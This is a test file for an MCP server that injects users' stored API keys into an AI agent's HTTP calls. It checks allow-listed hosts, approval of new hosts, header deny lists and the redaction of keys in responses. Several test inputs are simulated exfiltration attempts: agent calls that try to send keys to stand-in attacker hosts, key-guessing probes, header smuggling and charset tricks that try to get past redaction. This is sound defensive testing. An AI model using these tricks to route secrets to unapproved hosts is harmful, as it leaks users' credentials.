import { describe, expect, it } from 'vitest';
import { handleMcp, readCapped } from '../src/mcp';
import { encryptEntry, putSecret, type Placement } from '../src/store';
import { globalUsage, userUsage } from '../src/usage';
import { env, fake, newUser, ORIGIN, useFakeNetwork } from './helpers';

useFakeNetwork();

const KEY = 'sk-live-ABCDEF1234567890';

async function userWithKeys() {
	const user = newUser();
	await putSecret(env, user.id, 'API_KEY', { value: KEY, domains: ['api.example.com'], allowIn: ['header', 'url'] }, 20);
	await putSecret(env, user.id, 'WILD_KEY', { value: 'wild-secret-value', domains: ['*.example.org'] }, 20);
	await putSecret(env, user.id, 'BODY_KEY', { value: 'body-secret-value', domains: ['api.example.com'], allowIn: ['body'] }, 20);
	return user;
}

let nextId = 1;
function mcp(user: { id: number; login: string }, body: unknown, e = env) {
	return handleMcp(new Request(`${ORIGIN}/mcp`, { method: 'POST', body: JSON.stringify(body) }), e, { ...user, vault: null });
}
/** The API tool for an HTTP method, as a client picks it from the tool list. */
const toolFor = (method?: unknown) =>
	({ POST: 'call_api_create', PUT: 'call_api_update', PATCH: 'call_api_update', DELETE: 'call_api_delete' } as Record<string, string>)[
		String(method ?? 'GET').toUpperCase()
	] ?? 'call_api_read';
async function callNamed(user: { id: number; login: string }, name: string, args: Record<string, unknown>, e = env) {
	const json: any = await (await mcp(user, { jsonrpc: '2.0', id: nextId++, method: 'tools/call', params: { name, arguments: args } }, e)).json();
	return { isError: json.result.isError === true, text: json.result.content[0].text as string };
}
async function callTool(user: { id: number; login: string }, args: Record<string, unknown>, e = env) {
	return callNamed(user, toolFor(args.method), args, e);
}
/** Counts upstream calls; answers 200 "ok" unless given a handler. */
function countUpstream(handler: (req: Request) => Response = () => new Response('ok')) {
	const seen: Request[] = [];
	fake.upstream = (req) => (seen.push(req), handler(req));
	return seen;
}

describe('MCP endpoint', () => {
	it('answers notifications with 202 and unknown methods with -32601', async () => {
		const u = newUser();
		expect((await mcp(u, { jsonrpc: '2.0', method: 'notifications/initialized' })).status).toBe(202);
		expect(((await (await mcp(u, { jsonrpc: '2.0', id: 7, method: 'resources/list' })).json()) as any).error.code).toBe(-32601);
	});

	it('offers an /admin slash command (MCP prompt) and tool that link to the key manager', async () => {
		const u = newUser();
		const init: any = await (await mcp(u, { jsonrpc: '2.0', id: 1, method: 'initialize', params: {} })).json();
		expect(init.result.capabilities.prompts).toBeDefined();
		const get: any = await (await mcp(u, { jsonrpc: '2.0', id: 3, method: 'prompts/get', params: { name: 'admin' } })).json();
		expect(get.result.messages[0].content.text).toContain(`${ORIGIN}/admin`);
		const res: any = await (await mcp(u, { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'open_key_manager', arguments: {} } })).json();
		expect(res.result.structuredContent.url).toBe(`${ORIGIN}/admin`);
	});

	it('speaks English in tools, prompts and tool results', async () => {
		const u = await userWithKeys();
		const texts = [
			await (await mcp(u, { jsonrpc: '2.0', id: 1, method: 'tools/list' })).text(),
			await (await mcp(u, { jsonrpc: '2.0', id: 2, method: 'prompts/list' })).text(),
			await (await mcp(u, { jsonrpc: '2.0', id: 3, method: 'prompts/get', params: { name: 'admin' } })).text(),
			await (await mcp(u, { jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'open_key_manager', arguments: {} } })).text(),
			(await callTool(u, { url: 'https://evil.test/?k={{API_KEY}}' })).text,
			(await callTool(u, { url: 'not a url' })).text,
		];
		for (const text of texts) expect(text).not.toMatch(/[가-힣]/);
	});

	it("lists only the caller's tags and never the values", async () => {
		const a = await userWithKeys();
		const b = newUser();
		await putSecret(env, b.id, 'B_ONLY', { value: 'b-secret-value-123', domains: ['b.test'] }, 20);
		const text = await (await mcp(a, { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'list_keys', arguments: {} } })).text();
		expect(text).toContain('{{API_KEY}}');
		expect(text).not.toContain('B_ONLY');
		expect(text).not.toContain(KEY);
	});
});

describe('API tools', () => {
	it('injects into a header for an allowed domain, does not follow redirects, and redacts echoes', async () => {
		const u = await userWithKeys();
		const seen = countUpstream((req) => Response.json({ auth: req.headers.get('authorization'), b64: btoa(KEY) }));
		const { isError, text } = await callTool(u, { url: 'https://api.example.com/v1', headers: { Authorization: 'Bearer {{API_KEY}}' } });
		expect(isError).toBe(false);
		expect(seen[0].headers.get('authorization')).toBe(`Bearer ${KEY}`);
		expect(seen[0].redirect).toBe('manual');
		expect(text).not.toContain(KEY);
		expect(text).not.toContain(btoa(KEY));
		expect(text).toContain('[REDACTED:API_KEY]');
	});

	it('injects into the URL when the key allows it', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://api.example.com/v1?key={{API_KEY}}' })).isError).toBe(false);
		expect(seen[0].url).toBe(`https://api.example.com/v1?key=${KEY}`);
	});

	it("uses only the caller's keys", async () => {
		const a = await userWithKeys();
		const b = newUser();
		const seen = countUpstream();
		const res = await callTool(b, { url: 'https://api.example.com/', headers: { A: '{{API_KEY}}' } });
		expect(res).toMatchObject({ isError: true });
		expect(res.text).toContain('not registered');
		expect(seen.length).toBe(0);
		expect((await callTool(a, { url: 'https://api.example.com/', headers: { A: '{{API_KEY}}' } })).isError).toBe(false);
	});

	it("refuses tagless calls to hosts outside the user's own domains", async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const res = await callTool(u, { url: 'https://other.test/' });
		expect(res.isError).toBe(true);
		expect(res.text).toContain('is not a host any of your keys may go to');
		expect((await callTool(newUser(), { url: 'https://api.example.com/' })).isError).toBe(true); // no keys at all
		expect(seen.length).toBe(0);
		expect((await callTool(u, { url: 'https://api.example.com/public' })).isError).toBe(false);
		expect((await callTool(u, { url: 'https://x.example.org/public' })).isError).toBe(false);
		expect(seen.length).toBe(2);
	});

	it('blocks other domains and body placement unless allowed, but allows http and other ports on an allowed host', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://evil.example.net/', headers: { A: '{{API_KEY}}' } })).isError).toBe(true);
		expect((await callTool(u, { url: 'http://api.example.com:8080/', headers: { A: '{{API_KEY}}' } })).isError).toBe(false);
		expect(seen.pop()!.url).toBe('http://api.example.com:8080/');
		expect((await callTool(u, { url: 'ftp://api.example.com/', headers: { A: '{{API_KEY}}' } })).text).toBe('Blocked: only http:// and https:// URLs can be called.');
		expect((await callTool(u, { url: 'https://api.example.com/', method: 'POST', body: '{{API_KEY}}' })).isError).toBe(true);
		expect((await callTool(u, { url: 'https://api.example.com/', method: 'POST', body: '{{BODY_KEY}}' })).isError).toBe(false);
		expect((await callTool(u, { url: 'https://a.example.org/', headers: { A: '{{WILD_KEY}}' } })).isError).toBe(false);
		expect((await callTool(u, { url: 'https://example.org/', headers: { A: '{{WILD_KEY}}' } })).isError).toBe(true);
		expect((await callTool(u, { url: 'https://api.example.com/?k={{WILD_KEY}}' })).isError).toBe(true); // header-only by default
		expect(seen.length).toBe(2);
	});

	it('refuses a tag used twice in one request', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const res = await callTool(u, { url: 'https://api.example.com/?k={{API_KEY}}', headers: { Authorization: 'Bearer {{API_KEY}}' } });
		expect(res.isError).toBe(true);
		expect(res.text).toContain('only once');
		expect((await callTool(u, { url: 'https://api.example.com/', headers: { A: '{{API_KEY}}', B: '{{API_KEY}}' } })).isError).toBe(true);
		expect(seen.length).toBe(0);
	});

	it('keeps the port the agent wrote, also the default one written out', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://api.example.com:8443/', headers: { A: '{{API_KEY}}' } })).isError).toBe(false);
		expect((await callTool(u, { url: 'https://api.example.com:443/', headers: { A: '{{API_KEY}}' } })).isError).toBe(false);
		expect(seen.map((r) => r.url)).toEqual(['https://api.example.com:8443/', 'https://api.example.com/']);
	});

	it('refuses routing and range headers in any case', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const names = ['HOST', 'X-Forwarded-For', 'x-forwarded-host', 'Forwarded', 'X-Real-IP', 'X-Original-URL', 'X-Rewrite-Url', 'Range', 'If-Range',
			'Cf-Connecting-Ip', 'Proxy-Authorization', 'Connection', 'Keep-Alive', 'TE', 'Trailer', 'Transfer-Encoding', 'Upgrade', 'Content-Length'];
		for (const name of names) {
			const res = await callTool(u, { url: 'https://api.example.com/', headers: { [name]: 'x', A: '{{API_KEY}}' } });
			expect(res.isError, name).toBe(true);
			expect(res.text, name).toContain('header');
		}
		expect(seen.length).toBe(0);
	});

	it('gives an agent no way to tell a right guess at a key from a wrong one', async () => {
		const u = newUser();
		const SECRET = 'sk-ant-api03-q7Zp2xKw9LmN';
		await putSecret(env, u.id, 'ANTHROPIC', { value: SECRET, domains: ['api.anthropic.com'] }, 20);
		const guesses = [...'abcdefghijklmnopqrstuvwxyz0123456789-_'].map((c) => SECRET.slice(2, 13) + c);
		// Through an error message that quotes the URL, with no upstream call...
		const viaError = await callTool(u, { url: 'nope ' + guesses.join(' ') });
		expect(viaError.isError).toBe(true);
		expect(viaError.text).not.toContain('REDACTED');
		// ...and through an upstream API that echoes the path back.
		countUpstream((req) => new Response(`Invalid URL (GET ${new URL(req.url).pathname})`, { status: 404 }));
		const viaEcho = await callTool(u, { url: `https://api.anthropic.com/v1/${guesses.join('/')}` });
		expect(JSON.parse(viaEcho.text).body).not.toContain('REDACTED');
	});

	it('refuses MCP requests over 2 MB', async () => {
		const res = await mcp(newUser(), { jsonrpc: '2.0', id: 1, method: 'ping', params: { pad: 'x'.repeat(2 * 1024 * 1024) } });
		expect(res.status).toBe(413);
	});

	it('refuses request bodies over 1 MB', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const res = await callTool(u, { url: 'https://api.example.com/', method: 'POST', body: 'x'.repeat(1024 * 1024 + 1) });
		expect(res.isError).toBe(true);
		expect(res.text).toContain('1MB');
		expect(seen.length).toBe(0);
	});

	it('redacts before truncating a huge response', async () => {
		const u = await userWithKeys();
		// The key straddles the 100 000-character cut; the response is also over the 1 MB read cap.
		countUpstream(() => new Response('a'.repeat(100_000 - 10) + KEY + 'b'.repeat(1024 * 1024)));
		const { isError, text } = await callTool(u, { url: 'https://api.example.com/', headers: { A: '{{API_KEY}}' } });
		expect(isError).toBe(false);
		const result = JSON.parse(text);
		expect(result.truncated).toBe(true);
		// 10 characters of the key fall before the cut: none of them may survive.
		expect(result.body).not.toContain(KEY.slice(0, 6));
		for (let i = 0; i + 12 <= KEY.length; i++) expect(result.body).not.toContain(KEY.slice(i, i + 12));
		expect(result.body.length).toBeLessThanOrEqual(100_000);
	});

	it('counts calls and refuses over the per-minute limit', async () => {
		const u = await userWithKeys();
		const e = { ...env, PER_MINUTE_LIMIT: '2' };
		countUpstream();
		expect((await callTool(u, { url: 'https://api.example.com/' }, e)).isError).toBe(false);
		await mcp(u, { jsonrpc: '2.0', id: 1, method: 'tools/list' }, e); // not counted
		expect((await callTool(u, { url: 'https://api.example.com/' }, e)).isError).toBe(false);
		const third = await callTool(u, { url: 'https://api.example.com/' }, e);
		expect(third.isError).toBe(true);
		expect(third.text).toContain('per minute');
	});

	it('does not count refused calls', async () => {
		const u = await userWithKeys();
		const e = { ...env, PER_MINUTE_LIMIT: '1' };
		countUpstream();
		expect((await callTool(u, { url: 'ftp://api.example.com/' }, e)).isError).toBe(true);
		expect((await callTool(u, { url: 'https://api.example.com/' }, e)).isError).toBe(false);
	});

	it('does not count a call the service-wide limit refused against the user', async () => {
		const u = await userWithKeys();
		const e = { ...env, GLOBAL_DAILY_CALL_LIMIT: '0' };
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://api.example.com/' }, e)).text).toContain('service-wide');
		expect(seen).toHaveLength(0);
		expect((await userUsage(env, u.id).stats()).today).toBe(0);
	});

	it('does not mark a response that exactly fills the read cap as cut', async () => {
		const exact = new Response('x'.repeat(1024));
		expect(await readCapped(exact, 1024)).toEqual({ text: 'x'.repeat(1024), cut: false });
		const longer = new Response('x'.repeat(1025));
		expect(await readCapped(longer, 1024)).toEqual({ text: 'x'.repeat(1024), cut: true });
	});

	it('refuses when the service-wide daily limit is reached', async () => {
		const u = await userWithKeys();
		const today = (await globalUsage(env).stats()).today;
		const e = { ...env, GLOBAL_DAILY_CALL_LIMIT: String(today + 1) };
		countUpstream();
		expect((await callTool(u, { url: 'https://api.example.com/' }, e)).isError).toBe(false);
		const res = await callTool(u, { url: 'https://api.example.com/' }, e);
		expect(res.isError).toBe(true);
		expect(res.text).toContain('service-wide');
	});
});

describe('approving new hosts', () => {
	const VALUE = 'new-secret-value-123';
	const freshUser = async (tags = ['NEW'], allowIn: Placement[] = ['header', 'url']) => {
		const u = newUser();
		for (const tag of tags) await putSecret(env, u.id, tag, { value: VALUE, domains: [], allowIn }, 20);
		return u;
	};
	const pending = async (id: number) => (await userUsage(env, id).hostPairs()).pending.map((p) => `${p.tag}@${p.host}`);
	const queueAndApprove = async (id: number, tag: string, host: string) => {
		await userUsage(env, id).addPending(tag, host);
		expect(await userUsage(env, id).approve(tag, host, 0)).toBe('approved');
	};

	it('blocks a key on a new host, sends nothing, and queues it', async () => {
		const u = await freshUser();
		const seen = countUpstream();
		const res = await callTool(u, { url: 'https://collector.test/x', headers: { X: '{{NEW}}' } });
		expect(res.isError).toBe(true);
		expect(res.text).toContain("'collector.test'");
		expect(res.text).toContain(`${ORIGIN}/admin`);
		expect(res.text).toContain('Nothing was sent');
		expect(seen.length).toBe(0);
		expect(await pending(u.id)).toEqual(['NEW@collector.test']);
	});

	it('the SEC-10 path: after approval the same call goes through, on any scheme and port', async () => {
		const u = await freshUser();
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://collector.test/x', headers: { X: '{{NEW}}' } })).isError).toBe(true);
		expect(await userUsage(env, u.id).approve('NEW', 'collector.test', 0)).toBe('approved');
		for (const url of ['https://collector.test/x', 'http://collector.test:8080/y']) {
			expect((await callTool(u, { url, headers: { X: '{{NEW}}' } })).isError, url).toBe(false);
		}
		expect(seen.map((r) => r.headers.get('x'))).toEqual([VALUE, VALUE]);
		expect((await callTool(u, { url: 'https://other.test/', headers: { X: '{{NEW}}' } })).isError).toBe(true);
		expect(seen.length).toBe(2);
	});

	it('a legacy anywhere key is blocked until approved', async () => {
		const u = newUser();
		const entry = await encryptEntry(env, u.id, 'OLD', { value: 'legacy-value-123', domains: ['*'], allowIn: ['header'] });
		await env.SECRETS_KV.put(`secrets:v2:${u.id}`, JSON.stringify({ OLD: entry }));
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://anywhere.test/', headers: { X: '{{OLD}}' } })).text).toContain("isn't approved");
		expect(seen.length).toBe(0);
		expect(await pending(u.id)).toEqual(['OLD@anywhere.test']);
		expect(await userUsage(env, u.id).approve('OLD', 'anywhere.test', 0)).toBe('approved');
		expect((await callTool(u, { url: 'https://anywhere.test/', headers: { X: '{{OLD}}' } })).isError).toBe(false);
		expect(seen[0].headers.get('x')).toBe('legacy-value-123');
	});

	it('queues every unapproved pair of one call', async () => {
		const u = await freshUser(['A', 'B']);
		const seen = countUpstream();
		const res = await callTool(u, { url: 'https://two.test/?k={{B}}', headers: { X: '{{A}}' } });
		expect(res.text).toContain('{{B}}');
		expect(res.text).toContain('{{A}}');
		expect(seen.length).toBe(0);
		expect(await pending(u.id)).toEqual(['A@two.test', 'B@two.test']);
	});

	it('never queues wildcard, public-suffix or IPv6 hosts', async () => {
		const u = await freshUser();
		const seen = countUpstream();
		for (const url of ['https://*.evil.test/', 'https://co.uk/', 'http://[::1]/']) {
			const res = await callTool(u, { url, headers: { X: '{{NEW}}' } });
			expect(res.isError, url).toBe(true);
			expect(res.text, url).toContain("can't be approved");
		}
		expect(seen.length).toBe(0);
		expect(await pending(u.id)).toEqual([]);
	});

	it('says when the pending list is full', async () => {
		const u = await freshUser();
		for (let i = 0; i < 10; i++) await userUsage(env, u.id).addPending('NEW', `h${i}.test`);
		const res = await callTool(u, { url: 'https://eleventh.test/', headers: { X: '{{NEW}}' } });
		expect(res.text).toContain('full');
		expect(await pending(u.id)).not.toContain('NEW@eleventh.test');
	});

	it('approval does not lift placement rules', async () => {
		const u = await freshUser(['NEW'], ['header']);
		await queueAndApprove(u.id, 'NEW', 'h.test');
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://h.test/?k={{NEW}}' })).text).toContain("can't go in the url");
		expect(seen.length).toBe(0);
	});

	it('tagless calls follow approvals, not pending hosts', async () => {
		const u = await freshUser();
		await userUsage(env, u.id).addPending('NEW', 'p.test');
		const seen = countUpstream();
		expect((await callTool(u, { url: 'https://p.test/' })).isError).toBe(true);
		await userUsage(env, u.id).approve('NEW', 'p.test', 0);
		expect((await callTool(u, { url: 'https://p.test/' })).isError).toBe(false);
		expect(seen.length).toBe(1);
	});

	it('lists approved hosts and empty keys in list_keys', async () => {
		const u = await freshUser();
		const list = async () => (await callNamed(u, 'list_keys', {})).text;
		expect(await list()).toContain('{{NEW}} for no host yet (each new host waits for approval)');
		await queueAndApprove(u.id, 'NEW', 'collector.test');
		expect(await list()).toContain('{{NEW}} for collector.test (places:');
	});

	it('does not count blocked calls', async () => {
		const u = await freshUser();
		const before = (await userUsage(env, u.id).stats()).today;
		await callTool(u, { url: 'https://collector.test/', headers: { X: '{{NEW}}' } });
		expect((await userUsage(env, u.id).stats()).today).toBe(before);
	});
});


	it('refuses a tag in the URL fragment, which is never sent', async () => {
	const u = await userWithKeys();
	const seen = countUpstream();
	const res = await callTool(u, { url: 'https://api.example.com/#{{API_KEY}}' });
	expect(res.text).toBe("Blocked: tags can't be used in the URL fragment (after #); it is never sent.");
	expect(seen.length).toBe(0);
});

it('blocks a tag that changes the port after substitution', async () => {
	const u = await userWithKeys();
	const seen = countUpstream();
	expect((await callTool(u, { url: 'https://api.example.com:{{API_KEY}}/' })).isError).toBe(true);
	expect(seen.length).toBe(0);
});

describe('header values', () => {
	it('refuses non-ASCII header values before they reach the runtime, without echoing them', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const res = await callTool(u, { url: 'https://api.example.com/', headers: { Authorization: 'Bearer {{API_KEY}} é' } });
		expect(res.isError).toBe(true);
		expect(res.text).toBe("Header values must be printable ASCII (the 'Authorization' header is not).");
		expect(seen.length).toBe(0);
		expect((await callTool(u, { url: 'https://api.example.com/', headers: { Authorization: 'Bearer\t{{API_KEY}}' } })).isError).toBe(false);
		expect(seen[0].headers.get('authorization')).toBe(`Bearer\t${KEY}`);
	});
});

describe('response decoding', () => {
	const utf16 = (s: string, be = false, bom = false) => {
		const out = new Uint8Array((bom ? 2 : 0) + s.length * 2);
		if (bom) out.set(be ? [0xfe, 0xff] : [0xff, 0xfe]);
		for (let i = 0; i < s.length; i++) out[(bom ? 2 : 0) + i * 2 + (be ? 1 : 0)] = s.charCodeAt(i);
		return out;
	};
	const echo = (contentType: string | null, encode: (s: string) => Uint8Array) =>
		countUpstream((req) => new Response(encode(`auth=${req.headers.get('authorization')}`), contentType ? { headers: { 'Content-Type': contentType } } : {}));
	const body = async (u: { id: number; login: string }) => {
		const res = await callTool(u, { url: 'https://api.example.com/', headers: { Authorization: '{{API_KEY}}' } });
		expect(res.isError).toBe(false);
		return JSON.parse(res.text).body as string;
	};

	for (const [name, type, enc] of [
		['charset=utf-16le', 'text/plain; charset=utf-16le', (s: string) => utf16(s)],
		['charset=utf-16be', 'application/json; charset=UTF-16BE', (s: string) => utf16(s, true)],
		['a UTF-16LE byte order mark', 'text/plain', (s: string) => utf16(s, false, true)],
	] as const) {
		it(`decodes ${name} and masks the key`, async () => {
			const u = await userWithKeys();
			echo(type, enc);
			const b = await body(u);
			expect(b.replace(/\0/g, '')).not.toContain(KEY);
			expect(b).toContain('[REDACTED:API_KEY]');
		});
	}

	it('masks the key in UTF-16 bytes labelled as UTF-8', async () => {
		const u = await userWithKeys();
		echo('text/plain; charset=utf-8', (s) => utf16(s));
		expect((await body(u)).replace(/\0/g, '')).not.toContain(KEY);
	});

	// The response picks its own decoding, so a hostile one can turn plain key bytes into characters no
	// masked form matches. Whatever it picks, a key in the raw bytes must still come back masked.
	const ascii = (s: string) => new TextEncoder().encode(s);
	for (const [name, type, enc] of [
		['ASCII bytes labelled utf-16le', 'text/plain; charset=utf-16le', (s: string) => ascii(s)],
		['ASCII bytes labelled utf-16le at an odd offset', 'text/plain; charset=utf-16le', (s: string) => ascii('x' + s)],
		['ASCII bytes after a UTF-16LE byte order mark', 'text/plain', (s: string) => new Uint8Array([0xff, 0xfe, ...ascii(s)])],
		['UTF-16LE bytes labelled utf-16be', 'text/plain; charset=utf-16be', (s: string) => utf16(s)],
		['ASCII bytes after an iso-2022-jp shift', 'text/plain; charset=iso-2022-jp', (s: string) => new Uint8Array([0x1b, 0x24, 0x42, ...ascii(s)])],
	] as const) {
		it(`masks the key in ${name}`, async () => {
			const u = await userWithKeys();
			echo(type, enc);
			const b = await body(u);
			expect(b).toContain('[REDACTED:API_KEY]');
		});
	}

	it('masks a non-ASCII key whose UTF-8 bytes are labelled windows-1252', async () => {
		const u = newUser();
		const value = 'clé-secrète-valeur-1234';
		await putSecret(env, u.id, 'ACCENT', { value, domains: ['api.example.com'], allowIn: ['url'] }, 20);
		countUpstream(() => new Response(new TextEncoder().encode(`k=${value}`), { headers: { 'Content-Type': 'text/plain; charset=windows-1252' } }));
		const res = await callTool(u, { url: 'https://api.example.com/?k={{ACCENT}}' });
		expect(JSON.parse(res.text).body).toBe('k=[REDACTED:ACCENT]');
	});

	it('falls back to UTF-8 for an unknown charset', async () => {
		const u = await userWithKeys();
		countUpstream(() => new Response('hello', { headers: { 'Content-Type': 'text/plain; charset=nope' } }));
		expect(await body(u)).toBe('hello');
	});
});

describe('the API tool, split by what a call does', () => {
	const API_TOOLS = ['call_api_read', 'call_api_create', 'call_api_update', 'call_api_delete'];
	const list = async (u: { id: number; login: string }) =>
		((await (await mcp(u, { jsonrpc: '2.0', id: nextId++, method: 'tools/list' })).json()) as any).result.tools as any[];

	it('lists one tool per kind of call, each with a title and the hints Claude uses for permissions', async () => {
		const tools = await list(await userWithKeys());
		expect(tools.map((t) => t.name)).toEqual([...API_TOOLS, 'list_keys', 'open_key_manager']);
		const by = Object.fromEntries(tools.map((t) => [t.name, t]));
		const hints = (name: string) => {
			const { title, ...rest } = by[name].annotations;
			return rest;
		};
		expect(hints('call_api_read')).toEqual({ readOnlyHint: true, openWorldHint: true });
		expect(hints('call_api_create')).toEqual({ readOnlyHint: false, destructiveHint: false, openWorldHint: true });
		expect(hints('call_api_update')).toEqual({ readOnlyHint: false, destructiveHint: true, openWorldHint: true });
		expect(hints('call_api_delete')).toEqual({ readOnlyHint: false, destructiveHint: true, openWorldHint: true });
		expect(hints('list_keys')).toEqual({ readOnlyHint: true, openWorldHint: false });
		expect(hints('open_key_manager')).toEqual({ readOnlyHint: true, openWorldHint: false });
		for (const t of tools) {
			// The directory reads the title from the annotations; clients read the top-level one.
			expect(t.title).toBeTruthy();
			expect(t.annotations.title, t.name).toBe(t.title);
			expect(t.name.length).toBeLessThanOrEqual(64);
		}
	});

	it('takes only its own methods, and a body only where one can be sent', async () => {
		const by = Object.fromEntries((await list(newUser())).map((t) => [t.name, t.inputSchema.properties]));
		expect(by.call_api_read.method.enum).toEqual(['GET', 'HEAD']);
		expect(by.call_api_read.body).toBeUndefined();
		expect(by.call_api_create.method).toBeUndefined();
		expect(by.call_api_update.method.enum).toEqual(['PUT', 'PATCH']);
		expect(by.call_api_delete.method).toBeUndefined();
		const schemas = Object.fromEntries((await list(newUser())).map((t) => [t.name, t.inputSchema]));
		expect(schemas.call_api_update.required).toEqual(['url', 'method']);
	});

	it("keeps the user's keys out of the tool list, which the connector directory publishes", async () => {
		const withKeys = await list(await userWithKeys());
		const text = JSON.stringify(withKeys);
		for (const s of ['API_KEY', 'WILD_KEY', 'BODY_KEY', 'api.example.com', 'example.org']) expect(text).not.toContain(s);
		// The same for everyone, so it never goes stale in a client either.
		expect(JSON.stringify(await list(newUser()))).toBe(text);
		for (const t of withKeys.filter((t) => API_TOOLS.includes(t.name))) expect(t.description).toContain('list_keys');
	});

	it('list_keys shows each tag with its hosts and places, never a value', async () => {
		const u = await userWithKeys();
		const json: any = await (await mcp(u, { jsonrpc: '2.0', id: nextId++, method: 'tools/call', params: { name: 'list_keys', arguments: {} } })).json();
		const text: string = json.result.content[0].text;
		expect(json.result.isError).toBeUndefined();
		expect(text).toContain('{{API_KEY}}');
		expect(text).toContain('api.example.com');
		for (const secret of [KEY, 'wild-secret-value', 'body-secret-value']) expect(JSON.stringify(json)).not.toContain(secret);
		expect(json.result.structuredContent.keys).toContainEqual({ tag: 'API_KEY', hosts: ['api.example.com'], places: ['header', 'url'] });
		expect(json.result.structuredContent.keys).toHaveLength(3);
	});

	it('list_keys points to the key manager when there are no keys yet', async () => {
		const json: any = await (await mcp(newUser(), { jsonrpc: '2.0', id: nextId++, method: 'tools/call', params: { name: 'list_keys', arguments: {} } })).json();
		expect(json.result.content[0].text).toContain(`${ORIGIN}/admin`);
		expect(json.result.structuredContent.keys).toEqual([]);
	});

	it('sends each call with the method its tool stands for', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const url = 'https://api.example.com/v1/things';
		const headers = { Authorization: 'Bearer {{API_KEY}}' };
		expect((await callNamed(u, 'call_api_read', { url, headers })).isError).toBe(false);
		expect((await callNamed(u, 'call_api_read', { url, headers, method: 'HEAD' })).isError).toBe(false);
		expect((await callNamed(u, 'call_api_create', { url, headers, body: '{}' })).isError).toBe(false);
		expect((await callNamed(u, 'call_api_update', { url, headers, method: 'PATCH', body: '{}' })).isError).toBe(false);
		expect((await callNamed(u, 'call_api_delete', { url, headers })).isError).toBe(false);
		expect(seen.map((r) => r.method)).toEqual(['GET', 'HEAD', 'POST', 'PATCH', 'DELETE']);
	});

	it("refuses a method that isn't its own and names the tool to use, sending nothing", async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const url = 'https://api.example.com/v1/things';
		const cases: [string, Record<string, unknown>, string][] = [
			['call_api_read', { url, method: 'POST' }, 'call_api_create'],
			['call_api_read', { url, method: 'DELETE' }, 'call_api_delete'],
			['call_api_create', { url, method: 'GET' }, 'call_api_read'],
			['call_api_update', { url, method: 'POST' }, 'call_api_create'],
			['call_api_update', { url }, 'PUT or PATCH'],
			['call_api_delete', { url, method: 'PUT' }, 'call_api_update'],
		];
		for (const [tool, args, hint] of cases) {
			const r = await callNamed(u, tool, args);
			expect(r.isError, `${tool} ${JSON.stringify(args)}`).toBe(true);
			expect(r.text).toContain(hint);
		}
		expect(seen).toHaveLength(0);
	});

	it('refuses a body on a read instead of dropping it', async () => {
		const u = await userWithKeys();
		const seen = countUpstream();
		const r = await callNamed(u, 'call_api_read', { url: 'https://api.example.com/v1/q', body: '{"q":1}' });
		expect(r.isError).toBe(true);
		expect(r.text).toContain('call_api_create');
		expect(seen).toHaveLength(0);
	});

	it('answers the old single tool with the new names', async () => {
		const u = await userWithKeys();
		const json: any = await (await mcp(u, { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'call_api_with_tag', arguments: { url: 'https://api.example.com/' } } })).json();
		expect(json.error.code).toBe(-32602);
		for (const name of API_TOOLS) expect(json.error.message).toContain(name);
	});

	it("describes what the tools do without telling the model how to behave", async () => {
		const tools = await list(await userWithKeys());
		for (const t of tools) expect(t.description).not.toMatch(/\b(tell the user|show the link|you must|always|never)\b/i);
	});
});
